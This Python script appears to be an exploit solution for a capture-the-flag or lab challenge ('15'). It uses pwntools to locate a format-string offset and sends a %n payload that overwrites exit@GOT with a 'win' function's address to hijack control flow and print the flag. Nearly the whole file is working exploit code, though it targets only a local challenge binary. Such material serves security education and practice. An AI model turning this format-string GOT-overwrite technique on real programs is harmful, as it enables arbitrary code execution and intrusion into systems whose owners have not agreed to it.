"""15 GOT overwrite: find the format-string offset of our buffer, then let pwntools build a %n payload that
writes win's address into exit@GOT. The program's exit(0) then jumps to win."""
from common import chall, start, step, show, done, find_flag, protections
from pwn import FmtStr, fmtstr_payload


elf, path, _ = chall("15")
show("protections", protections(elf))
show("exit@GOT", hex(elf.got["exit"]))
show("win", hex(elf.symbols["win"]))


def send_fmt(payload):
    _, p = start("15")
    p.sendlineafter(b"Feedback: ", payload)
    out = p.recvall(timeout=2)
    p.close()
    return out


step("FmtStr sends test strings until it finds which %N$p points at our own buffer")
offset = FmtStr(send_fmt).offset
show("offset", offset)
payload = fmtstr_payload(offset, {elf.got["exit"]: elf.symbols["win"]}, write_size="short")
show("payload length", len(payload))
out = send_fmt(payload)
done(find_flag(out))
